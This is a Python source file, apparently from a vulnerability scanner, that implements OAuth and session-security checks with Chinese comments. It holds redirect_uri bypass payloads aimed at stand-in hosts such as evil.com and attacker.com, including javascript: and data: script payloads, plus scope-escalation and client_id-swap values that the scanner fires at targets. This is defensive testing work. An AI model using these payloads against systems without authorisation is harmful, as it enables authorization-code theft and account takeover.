        "/login/oauth/authorize", "/oauth/auth", "/oauth/authorization",
        "/oauth/v1/authorize", "/oauth/v2/authorize", "/api/oauth/authorize",
        "/api/oauth2/authorize", "/connect/authorize", "/auth/authorize",
    ]

    TOKEN_PATHS = [
        "/oauth/token", "/oauth2/token", "/token",
        "/oauth/v1/token", "/oauth/v2/token", "/api/oauth/token",
        "/api/oauth2/token", "/connect/token", "/auth/token",
    ]

    REDIRECT_URI_PAYLOADS = [
        "https://evil.com/callback", "http://localhost:8080/callback",
        "https://attacker.com/oauth_callback", "http://127.0.0.1:8888/callback",
        "https://evil.com/oauth/callback", "http://localhost:3000/auth/callback",
        "https://attacker.com/callback?x=1", "https://evil.com/%2e%2e/",
        "https://evil.com//", "https://evil.com%2e%2e",
        "https://evil.com", "https://evil.com/",
        "https://evil.com/?x=", "https://evil.com#@target",
        "https://evil.com.evil.xyz", "https://evil.com%2f%2fcallback",
        "https://evil.com/%2e", "https://evil.com\u002e\u002e/",
        # P2: Enhance redirect_uri bypass variants (retain existing entries and append after them)
        "https://trusted.com@evil.com/callback",
        "https://admin@evil.com/callback",
        "https://trusted.com@evil.com",
        "https://evil.com%40trusted.com/",
        "https://evil.com%252f%252ftrusted.com/",
        "https://trusted.com.evil.com",
        "https://evil.com/\n/callback",
        "https://evil.com/\r/callback",
        "https://trusted.com/%2e%2e/evil.com",
        "https://trusted.com/..%2fevil.com",
        "javascript:alert(1)//trusted.com",
        "vbscript:msgbox(1)//trusted.com",
        "data:text/html,<script>location='https://evil.com'</script>",
    ]

    SCOPE_PAYLOADS = [
        "admin", "superuser", "root", "all", "*", "full_access",
        "bypass_2fa", "manage_account", "transfer_funds", "withdraw",
        "admin_all", "user:full_access", "openid offline_access admin",
        "wallet:accounts:all", "payment:process", "role:admin", "permission:all",
    ]

    CLIENT_ID_PAYLOADS = [
        "1234567890", "test", "public", "abc123", "client123",
        "webapp", "mobile", "spa", "admin", "system",
    ]

    OAUTH_INDICATORS = [
        "code=", "access_token=", "refresh_token=", "token_type=",
        "expires_in=", "scope=", "state=", "client_id=",
        "redirect_uri=", "response_type=code", "response_type=token",
        "grant_type=", "authorization_code", "implicit", "password",
        "client_credentials", "refresh_token",
    ]

    # —— 模式C（2026-11-23 接线 oauth-authorization-server-exposure，只背书不替代）——
    NUCLEI_TEMPLATE_IDS = ("oauth-authorization-server-exposure",)
    NUCLEI_REQUIRED_SLICES = ("http/miscellaneous",)
    _TOOL_BACKING_TYPE_DISCOVERY = "OAuth 端点发现"

    @staticmethod
    def _tool_origin(url: str) -> str:
        """提取 scheme://netloc（小写），用于同源比对。"""
        try:
            from urllib.parse import urlsplit
            _p = urlsplit(str(url or '').strip())
            return f'{_p.scheme.lower()}://{_p.netloc.lower()}'
        except Exception:
            return ''

    def _apply_tool_backing_oauth(self, finding: Dict, target: str = '') -> Dict:
        """给 OAuth 端点发现行补 nuclei 模板出处（模式C：只背书、不替代）。

        2026-11-23 接线 oauth-authorization-server-exposure（http/miscellaneous/，info，
        TLS 线与低档线整目录放行）：
        · 模板事实 = GET /.well-known/oauth-authorization-server 返回 issuer +
          authorization_endpoint（RFC 8414 元数据暴露）；
        · 引擎事实 = authorize/token 路径或 OAuth 参数特征 ⇒ OAuth 端点存在；
        · 两者路径不同（元数据端点 vs authorize/token）⇒ 按同主机 OAuth 暴露面 origin
          级对齐（同 graphql「graphiql-exposure 背书端点发现」先例），范围 same-origin；
        · redirect_uri 绕过/scope/client_id 等授权流攻击行无同事实模板 ⇒ 不背书
          （账本口径：授权流语义判定仍自研；ssrf-via-oauth-misconfig medium 被两条线
          severity=low,info 滤掉 ⇒ 刻意不接，防假覆盖）；
        · 只补出处：不改 severity / type / confidence，不新增条目，零网络请求。
        """
        if not isinstance(finding, dict) or not finding:
            return finding
        if str(finding.get('type') or '') != self._TOOL_BACKING_TYPE_DISCOVERY:
            return finding
        try:
            from vulnclaw.core.tool_judges import tool_upgrades
            _hits = tool_upgrades(
                target or str(finding.get('url') or ''),
                template_any=self.NUCLEI_TEMPLATE_IDS,
                require_slices=self.NUCLEI_REQUIRED_SLICES,
                type_prefix='Nuclei',
                source='nuclei',
            )
        except Exception as e:
            self.log_debug(f'OAuth 工具背书查询失败: {e}')
            return finding
        if not _hits:
            return finding
        _engine_origin = self._tool_origin(str(finding.get('url') or ''))
        for _h in _hits:
            _tid = str(_h.get('template_id') or '').strip()
            _hit_origin = self._tool_origin(str(_h.get('url') or '') or str(_h.get('parameter') or ''))
            if not _tid or not _engine_origin or _hit_origin != _engine_origin:
                continue
            finding['judged_by'] = 'tool:nuclei'
            finding['template_id'] = _tid
            finding['tool_severity'] = _h.get('severity')
            finding['tool_endorsement_scope'] = 'same-origin'
            finding['evidence'] = str(finding.get('evidence') or '') + (
                f"；工具模板 {_tid} 独立命中同一事实（模板档位 {_h.get('severity')}，"
                '同主机 OAuth 暴露面）')
            return finding
        return finding

    async def check(
        self,
        url: str,
        param: str,
        normal_resp: Tuple[int, str, Dict],
        parsed_query: str,
        session,
        **kwargs
    ) -> Optional[Dict]:
        if await self._is_oauth_endpoint(url):
            return self._apply_tool_backing_oauth({
                'url': url,
                'type': 'OAuth 端点发现',
                'engine_confidence': '信息',
                'confidence': 'medium',
                'evidence': f'发现 OAuth 端点: {url}',
                'diff_ratio': 0.0,
                'is_endpoint': True
            }, target=url)
        return None

    async def _is_oauth_endpoint(self, url: str) -> bool:
        url_lower = url.lower()
        for path in self.AUTHORIZE_PATHS + self.TOKEN_PATHS:
            if path in url_lower:
                return True
        parsed = urlparse(url)
        qs = parse_qs(parsed.query)
        if 'client_id' in qs or 'redirect_uri' in qs or 'response_type' in qs:
            return True
        return False

    async def discover_endpoints(self, base_url: str, session) -> List[Dict]:
        endpoints = []
        base = base_url.rstrip('/')

        for path in self.AUTHORIZE_PATHS:
            test_url = base + path
            try:
                resp = await async_get(test_url, session=session, timeout=5)
                if isinstance(resp, tuple):
                    status = resp[0]
                    text = resp[1]
                else:
                    status = resp.status
                    text = await resp.text()

                # See docs/records/incidents/2026-09-21-oauth-false-positives.md - The root cause of 12 systematic false positives in one round: the original criterion `status in (200,400,405) or 'oauth' in text`...
                _lower = (text or "").lower()
                _oauth_marker = any(m in _lower for m in (
                    'response_type', 'client_id', 'redirect_uri', 'grant_type',
                    'invalid_client', 'unsupported_response_type', 'authorization_endpoint',
                ))
                if not _oauth_marker:
                    logger.debug(f"⏭️ [OAuth] 跳过（响应无 OAuth 语义标记，疑似 SPA 兜底页）: {test_url}")
                    continue
                if await _is_catch_all_safe(test_url, status, text, session):
                    continue
                if status in (200, 400, 405):
                    parsed = urlparse(test_url)
                    params = parse_qs(parsed.query)
                    endpoints.append({
                        'type': 'authorize',
                        'url': test_url,
                        'params': {k: v[0] if v else '' for k, v in params.items()},
                        'status': status
                    })
                    logger.info(f"🎯 发现 OAuth 授权端点: {test_url}")
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")

        for path in self.TOKEN_PATHS:
            test_url = base + path
            try:
                resp = await async_get(test_url, session=session, timeout=5)
                if isinstance(resp, tuple):
                    status, text = resp[0], (resp[1] if len(resp) > 1 else "")
                else:
                    status, text = resp.status, await resp.text()

                _tl = (text or "").lower()
                _token_marker = ('token' in _tl or '"error"' in _tl or _tl.strip().startswith('{'))
                if not _token_marker:
                    logger.debug(f"⏭️ [OAuth] 跳过（响应无 token 语义标记）: {test_url}")
                    continue
                if await _is_catch_all_safe(test_url, status, text, session):
                    continue
                if status in (200, 400, 405):
                    endpoints.append({
                        'type': 'token',
                        'url': test_url,
                        'params': {},
                        'status': status
                    })
                    logger.info(f"🎯 发现 OAuth Token 端点: {test_url}")
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")

        return endpoints

    def _classify_redirect_uri(self, payload: str) -> str:
        """按绕过类型给 redirect_uri 变体打标签，用于 evidence 区分。"""
        low = payload.lower()
        if '\r' in payload or '\n' in payload:
            return '换行截断'
        if low.startswith(('javascript:', 'vbscript:', 'data:', 'file:')):
            return '非http scheme混淆'
        if '@' in payload:
            return '@混淆'
        if '..' in payload or '%2e' in low:
            return '路径穿越'
        if '%40' in low or '%252' in low or '%2f' in low:
            return '编码/双重编码'
        try:
            host = urlparse(payload).hostname or ''
        except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            host = ''
        if host.endswith('.evil.com') and 'trusted.com' in host:
            return '后缀附加'
        return '外域跳转'

    async def test_redirect_uri_hijack(self, url: str, params: Dict, session) -> Optional[Dict]:
        if 'redirect_uri' not in params:
            return None

        parsed = urlparse(url)
        legit_host = (parsed.hostname or '').lower()

        for evil_redirect in self.REDIRECT_URI_PAYLOADS:
            test_params = params.copy()
            test_params['redirect_uri'] = evil_redirect

            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))

            try:
                resp = await async_get(test_url, session=session, timeout=10, allow_redirects=False)
                if isinstance(resp, tuple):
                    status = resp[0]
                    body = resp[1]
                    headers = resp[2] if len(resp) > 2 else {}
                else:
                    status = resp.status
                    try:
                        body = await resp.text()
                    except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                        body = ""
                    headers = resp.headers
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")
                continue

            location = ""
            for _k, _v in (headers or {}).items():
                if str(_k).lower() == "location":
                    location = str(_v)
                    break

            bypass_type = self._classify_redirect_uri(evil_redirect)
            loc_host = (urlparse(location).hostname or '').lower()
            combined = f"{location} {body}"
            has_authcode = ('code=' in combined) or ('token=' in combined)

            high_types = ('@混淆', '外域跳转')

            if has_authcode and loc_host and legit_host and loc_host != legit_host:
                return {
                    'url': url,
                    'type': f'OAuth Redirect URI 绕过({bypass_type})',
                    'severity': 'Critical',
                    'confidence': 'high' if bypass_type in high_types else 'medium',
                    'payload': evil_redirect,
                    'evidence': (f'redirect_uri 变体 {evil_redirect} 被接受，授权码被发往非授权域 '
                                 f'{loc_host}（基准域 {legit_host or parsed.netloc}），可能造成授权码泄露'),
                    'recommendation': '严格按白名单校验 redirect_uri，禁止子串/前缀/后缀匹配，'
                                      '对 @、编码、换行等混淆须先规范化再比对',
                    'method': 'redirect_uri_bypass',
                }

            # Fallback (low risk): The server reflects the attacker's host into the Location header and jumps to an external domain (including no code scenarios)
            evil_host = (urlparse(evil_redirect).hostname or '').lower()
            if (
                status in (301, 302, 303)
                and loc_host and legit_host
                and loc_host != legit_host
                and evil_host and loc_host.endswith(evil_host)
            ):
                return {
                    'url': url,
                    'type': f'OAuth Redirect URI 外域反射({bypass_type})',
                    'severity': 'Low',
                    'confidence': 'low',
                    'payload': evil_redirect,
                    'evidence': f'服务端将 redirect_uri {evil_redirect} 反射进 Location {location}（外域 {loc_host}）',
                    'recommendation': '强制校验 redirect_uri 白名单并绑定 client_id',
                    'method': 'redirect_uri_reflection',
                }
        return None

    async def test_state_missing(self, url: str, params: Dict) -> Optional[Dict]:
        if not (params.get('response_type') or params.get('client_id')):
            logger.debug(
                f"⏭️ [OAuth] 非授权请求形状（无 response_type/client_id），跳过 state 判定: {url}")
            return None
        if 'state' not in params or not params['state']:
            return {
                'url': url,
                'type': 'OAuth State 参数缺失',
                'severity': 'Medium',
                'confidence': 'high',
                'evidence': '授权请求中未包含 state 参数，可能存在 CSRF 攻击风险',
                'recommendation': '在授权请求中添加随机 state 参数，并在回调中验证'
            }
        return None

    async def test_scope_elevation(self, url: str, params: Dict, session) -> Optional[Dict]:
        if 'scope' not in params:
            return None

        orig_scope = params['scope']

        for evil_scope in self.SCOPE_PAYLOADS[:5]:
            new_scope = orig_scope + ' ' + evil_scope
            test_params = params.copy()
            test_params['scope'] = new_scope

            parsed = urlparse(url)
            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))

            try:
                resp = await async_get(test_url, session=session, timeout=10, allow_redirects=False)
                if isinstance(resp, tuple):
                    status = resp[0]
                    headers = resp[2] if len(resp) > 2 else {}
                else:
                    status = resp.status
                    headers = resp.headers

                location = headers.get('Location', '')

                if status in (200, 302) and 'code=' in location and 'error' not in location:
                    return {
                        'url': url,
                        'type': 'OAuth Scope 权限提升',
                        'severity': 'Info',
                        'confidence': 'low',
                        'needs_manual': True,
                        'payload': evil_scope,
                        'evidence': f'允许添加额外 Scope: {evil_scope}，原 Scope: {orig_scope}',
                        'recommendation': '验证请求的 Scope 是否属于客户端允许的范围'
                    }
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")
        return None

    async def test_client_id_swap(self, url: str, params: Dict, session) -> Optional[Dict]:
        if 'client_id' not in params:
            return None

        orig_client = params['client_id']

        for fake_client in self.CLIENT_ID_PAYLOADS[:5]:
            if fake_client == orig_client:
                continue

            test_params = params.copy()
            test_params['client_id'] = fake_client

            parsed = urlparse(url)
            new_query = urlencode(test_params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))

            try:
                resp = await async_get(test_url, session=session, timeout=10, allow_redirects=False)
                if isinstance(resp, tuple):
                    status = resp[0]
                    headers = resp[2] if len(resp) > 2 else {}
                else:
                    status = resp.status
                    headers = resp.headers

                location = headers.get('Location', '')

                if status in (200, 302) and 'code=' in location:
                    return {
                        'url': url,
                        'type': 'OAuth Client ID 篡改',
                        'severity': 'High',
                        'confidence': 'medium',
                        'payload': fake_client,
                        'evidence': f'client_id 可被替换为 {fake_client}，仍返回授权码',
                        'recommendation': '验证 client_id 与回调 URI 的绑定关系'
                    }
            except Exception:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
                logger.debug("suppressed exception (engine audit)")
        return None

    async def test_race_condition(self, url: str, params: Dict, session) -> Optional[Dict]:
        tasks = []
        for _ in range(5):
            parsed = urlparse(url)
            new_query = urlencode(params, doseq=True)
            test_url = urlunparse((
                parsed.scheme, parsed.netloc, parsed.path,
                parsed.params, new_query, parsed.fragment
            ))
            tasks.append(async_get(test_url, session=session, timeout=10, allow_redirects=False))

        responses = await asyncio.gather(*tasks, return_exceptions=True)

        success_codes = []
        for resp in responses:
            if isinstance(resp, Exception):
                continue
            if isinstance(resp, tuple):
                status = resp[0]
                headers = resp[2] if len(resp) > 2 else {}
            else:
                status = resp.status
                headers = resp.headers

            location = headers.get('Location', '')
            if status in (301, 302, 303) and 'code=' in location:
                success_codes.append(location)

        if len(success_codes) >= 2:
            return {
                'url': url,
                'type': 'OAuth 并发授权码竞争',
                'severity': 'High',
                'confidence': 'medium',
                'evidence': f'并发请求产生 {len(success_codes)} 个不同的授权码，可能存在竞争条件',
                'recommendation': '确保授权码只能使用一次，且用户会话与 code 绑定'
            }
        return None

    async def ai_analyze_oauth(self, url: str, params: Dict, response_text: str) -> Dict:
        # T12: Converge to the registry (oauth.analyze), retain word by word, only change the reference; fallback to embedded original text on failure.
        from vulnclaw.ai.prompt_registry import render_or_fallback as _rof

        prompt = _rof(
            "oauth.analyze",
            "\n"
            "你是一个 OAuth 安全专家。请分析以下 OAuth 授权请求，找出潜在的安全问题。\n"
            "\n"
            "授权 URL: {url}\n"
            "请求参数: {params_json}\n"
            "响应片段: {resp}\n"
            "\n"
            "请分析：\n"
            "1. 是否存在 redirect_uri 劫持风险\n"
            "2. 是否缺少 state 参数（CSRF 风险）\n"
            "3. scope 是否包含敏感权限\n"
            "4. 其他 OAuth 配置问题\n"
            "\n"
            "输出 JSON：\n"
            "{\n"
            "  \"issues\": [\"问题1\", \"问题2\"],\n"
            "  \"severity\": \"Critical/High/Medium/Low\",\n"
            "  \"recommendations\": [\"建议1\", \"建议2\"],\n"
            "  \"overall_score\": 0-100\n"
            "}\n",
            url=url,
            params_json=json.dumps(params, indent=2, ensure_ascii=False),
            resp=response_text[:1000] if response_text else '无',
        )
        try:
            from vulnclaw.ai.core import get_llm_client
            client = get_llm_client()
            result = await client.ask(
                prompt,
                system="只输出 JSON，不要解释。",
                temperature=0.1,
                wrap_data=True
            )
            cleaned = clean_ai_json(result)
            json_match = re.search(r'\{.*\}', cleaned, re.DOTALL)
            if json_match:
                return json.loads(json_match.group())
        except Exception as e:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            logger.debug(f"AI OAuth 分析失败: {e}")

        return {"issues": [], "severity": "Low", "recommendations": [], "overall_score": 70}

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        findings = []

        endpoints = await self.discover_endpoints(target, session)

        if not endpoints:
            logger.info("ℹ️ 未发现 OAuth 端点，跳过检测")
            return findings

        logger.info(f"🔍 发现 {len(endpoints)} 个 OAuth 端点")

        for endpoint in endpoints:
            if endpoint['type'] != 'authorize':
                continue

            url = endpoint['url']
            params = endpoint['params']

            logger.info(f"🔐 测试 OAuth 授权端点: {url}")

            result = await self.test_redirect_uri_hijack(url, params, session)
            if result:
                findings.append(result)

            result = await self.test_state_missing(url, params)
            if result:
                findings.append(result)

            result = await self.test_scope_elevation(url, params, session)
            if result:
                findings.append(result)

            result = await self.test_client_id_swap(url, params, session)
            if result:
                findings.append(result)

            result = await self.test_race_condition(url, params, session)
            if result:
                findings.append(result)

        logger.info(f"✅ OAuth 扫描完成，发现 {len(findings)} 个问题")
        return findings


class SessionEngine(BaseEngine):
    """会话安全检测引擎"""

    name = "session"
    description = "会话安全检测引擎"

    async def check(self, url, param, normal_resp, parsed_query, session, **kwargs) -> Optional[Dict]:
        return None

    async def scan(self, target: str, session, **kwargs) -> List[Dict]:
        findings = []
        logger.info(f"🔐 开始 Session 安全检测: {target}")

        try:
            resp = await async_get(target, session=session, timeout=settings.timeout)
            if isinstance(resp, tuple):
                status, text, headers = resp
            else:
                await resp.text()
                headers = dict(resp.headers)

            set_cookie = headers.get("Set-Cookie", "")
            if set_cookie:
                findings.extend(self._analyze_cookie_security(set_cookie, target))

            if "jsessionid" in target.lower() or "sid=" in target.lower():
                findings.append({
                    "type": "Session ID 在 URL 中",
                    "url": target,
                    "severity": "High",
                    "confidence": "high",
                    "evidence": "Session ID 出现在 URL 中，可能泄露到 Referer/日志",
                    "recommendation": "使用 Cookie 传递 Session ID，不要放在 URL 中"
                })

            cookies = self._extract_cookies(set_cookie)
            for cookie_name, cookie_value in cookies.items():
                if "session" in cookie_name.lower() or "sid" in cookie_name.lower() or "token" in cookie_name.lower():
                    entropy_finding = self._analyze_session_id_entropy(cookie_name, cookie_value, target)
                    if entropy_finding:
                        findings.append(entropy_finding)

        except Exception as e:  # noqa: BLE001 - Fault-tolerant path, single-point exceptions must not interrupt the main process
            logger.warning(f"Session 检测失败: {e}")

        logout_findings = await self._test_logout_bypass(target, session)
        findings.extend(logout_findings)

        findings.extend(await self._test_session_fixation(target, session))
        findings.extend(await self._test_session_no_expiry(target, session))

        unique = []
        seen = set()
        for f in findings:
            key = (f.get("type"), f.get("url"))
            if key not in seen:
                seen.add(key)
                unique.append(f)

        return unique

    def _extract_cookies(self, set_cookie: str) -> Dict[str, str]:
        """逐条取 `name=value`（共享实现，见 core.utils.parse_set_cookie_header）。

        2026-11-04 修复：原实现按 `,` 切分，`Expires=Wed, 21 Oct 2026 07:28:00 GMT`
        的日期逗号会造出名为 `21 Oct 2026 07:28:00 GMT; Path` 的伪 cookie。
        """
        cookies = {}
        for part in parse_set_cookie_header(set_cookie):
            part = part.strip()
            if "=" in part:
                name, value = part.split("=", 1)
                cookies[name.strip()] = value.strip()
        return cookies

    def _analyze_cookie_security(self, set_cookie: str, url: str) -> List[Dict]:
        findings = []
        cookie_parts = [p.strip() for p in parse_set_cookie_header(set_cookie)]

        for cookie in cookie_parts:
            if "=" not in cookie:
                continue
            name = cookie.split("=")[0].strip()

            if "secure" not in cookie.lower():
                findings.append({
                    "type": "Cookie 缺少 Secure 标志",
                    "url": url,
                    "severity": "Medium",
                    "confidence": "high",
                    "evidence": f"Cookie {name} 未设置 Secure 标志，可能通过 HTTP 明文传输",
                    "recommendation": "为 Cookie 添加 Secure 标志，确保仅通过 HTTPS 传输"
                })

            if "httponly" not in cookie.lower():
                findings.append({
                    "type": "Cookie 缺少 HttpOnly 标志",
                    "url": url,
                    "severity": "Medium",
                    "confidence": "high",
                    "evidence": f"Cookie {name} 未设置 HttpOnly 标志，可能被 XSS 窃取",
                    "recommendation": "为 Cookie 添加 HttpOnly 标志，防止 XSS 窃取"
                })

            if "samesite" not in cookie.lower():
                findings.append({
                    "type": "Cookie 缺少 SameSite 标志",
                    "url": url,
                    "severity": "Low",
                    "confidence": "medium",
                    "evidence": f"Cookie {name} 未设置 SameSite 标志，可能存在 CSRF 风险",
                    "recommendation": "设置 SameSite=Lax 或 Strict 防止 CSRF"
                })

        return findings

    def _analyze_session_id_entropy(self, cookie_name: str, cookie_value: str, url: str) -> Optional[Dict]:
        # See docs/records/incidents/2026-09-30-session-id-timestamp-dead-branch.md - The 'timestamp' criterion must be **before** the length criterion: `^\d{10}$` necessarily satisfies len < 16 ⇒ The dead...
        if re.match(r'^\d{10}$', cookie_value):
            return {
                "type": "Session ID 可能为时间戳",
                "url": url,
                "severity": "High",
                "confidence": "high",
                "evidence": f"Session ID ({cookie_name}) 看起来像时间戳，可能可预测",
                "recommendation": "使用加密安全的随机数生成 Session ID"
            }

        if len(cookie_value) < 16:
            return {
                "type": "Session ID 长度过短",
                "url": url,
                "severity": "Medium",
                "confidence": "high",
                "evidence": f"Session ID ({cookie_name}) 长度仅 {len(cookie_value)} 字符，低于 16 字符安全标准",
                "recommendation": "生成至少 128 位（约 32 字符）的 Session ID"
            }

        if re.match(r'^[0-9]+$', cookie_value):
            return {
                "type": "Session ID 字符集过于简单",
                "url": url,
                "severity": "Medium",
                "confidence": "high",
                "evidence": f"Session ID ({cookie_name}) 仅包含数字，可预测性高",
                "recommendation": "使用包含大小写字母和数字的随机 Session ID"
            }

        return None

    async def _test_logout_bypass(self, target: str, session) -> List[Dict]:
        findings = []

        logout_paths = ["/logout", "/signout", "/exit", "/auth/logout"]
        for path in logout_paths:
            logout_url = target.rstrip("/") + path
            try:
                resp = await async_get(logout_url, session=session, timeout=5, allow_redirects=False)
                if isinstance(resp, tuple):
                    status = resp[0]
                else:
                    status = resp.status

                if status in (302, 303):
                    findings.append({
                        "type": "注销端点发现",
                        "url": logout_url,
                        "severity": "Info",
                        "confidence": "medium",
                        "evidence": f"发现注销端点，状态码 {status}",
                        "recommendation": "手动验证注销后 Session 是否失效"
                    })
                    break
            except Exception:  # noqa: BLE001 (2026-09-18 by bare except narrowed)
                logger.debug("suppressed exception (engine audit)")

        return findings

    async def _test_session_fixation(self, target: str, session) -> List[Dict]:
        """P2-3: 会话固定检测——注入攻击者指定的 Session ID，
        若服务器接受并在后续响应中继续使用 → 登录后未重新生成会话，存在固定漏洞。"""
        findings = []
        try:
            resp = await async_get(target, session=session, timeout=settings.timeout)
            if isinstance(resp, tuple):
                _, _, headers = resp
            else:
                headers = dict(resp.headers)
            set_cookie = headers.get("Set-Cookie", "")
            cookies = self._extract_cookies(set_cookie)
            session_names = [n for n in cookies if "session" in n.lower() or "sid" in n.lower() or "token" in n.lower()]
            if not session_names:
                return findings
            session_name = session_names[0]
            fixed_value = "vulnclaw_fixed_sess_0001"
            custom_cookie = f"{session_name}={fixed_value}"
            resp2 = await async_get(
                target, session=session,
                headers={"Cookie": custom_cookie},
                timeout=settings.timeout, allow_redirects=False,
            )
            if isinstance(resp2, tuple):
                resp2_headers = resp2[2] if len(resp2) > 2 else {}
            else:
                resp2_headers = dict(resp2.headers)
            new_set_cookie = resp2_headers.get("Set-Cookie", "")
            if fixed_value in new_set_cookie:
                findings.append({
                    "type": "会话固定（Session Fixation）",
                    "url": target,
                    "severity": "High",
                    "confidence": "high",
                    "evidence": f"服务器接受攻击者指定的 Session ID '{session_name}={fixed_value}' 并在后续响应中继续使用，登录后未重新生成会话",
                    "recommendation": "登录成功时必须重新生成 Session ID，且不继承登录前会话"
                })
            elif not new_set_cookie:
                findings.append({
                    "type": "会话固定疑似（未重新生成 Session）",
                    "url": target,
                    "severity": "Medium",
                    "confidence": "medium",
                    "evidence": f"注入 '{session_name}={fixed_value}' 后服务器未重新生成会话 Cookie，存在会话固定风险",
                    "recommendation": "登录成功时重新生成 Session ID 并轮换 Cookie 值"
                })
        except Exception as e:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
            logger.warning(f"会话固定检测失败: {e}")
        return findings

    async def _test_session_no_expiry(self, target: str, session) -> List[Dict]:
        """P2-3: 会话不失效检测——Session Cookie 无过期时间（长会话/并发登录不失效风险）。"""
        findings = []
        try:
            resp = await async_get(target, session=session, timeout=settings.timeout)
            if isinstance(resp, tuple):
                _, _, headers = resp
            else:
                headers = dict(resp.headers)
            set_cookie = headers.get("Set-Cookie", "")
            if not set_cookie:
                return findings
            cookies = self._extract_cookies(set_cookie)
            session_names = [n for n in cookies if "session" in n.lower() or "sid" in n.lower()]
            if not session_names:
                return findings
            if "expires" not in set_cookie.lower() and "max-age" not in set_cookie.lower():
                findings.append({
                    "type": "Session Cookie 无过期时间",
                    "url": target,
                    "severity": "Low",
                    "confidence": "medium",
                    "evidence": f"会话 Cookie ({session_names[0]}) 未设置 Expires/Max-Age，仅随浏览器关闭失效；"
                                "若注销后会话仍有效则存在'同时登录不失效'风险",
                    "recommendation": "设置合理的会话过期时间；注销时强制服务端使会话失效"
                })
        except Exception:  # noqa: BLE001 - T15: Fault-tolerant path, single-point exception must not interrupt the main process
            logger.debug("suppressed exception (engine audit)")
        return findings


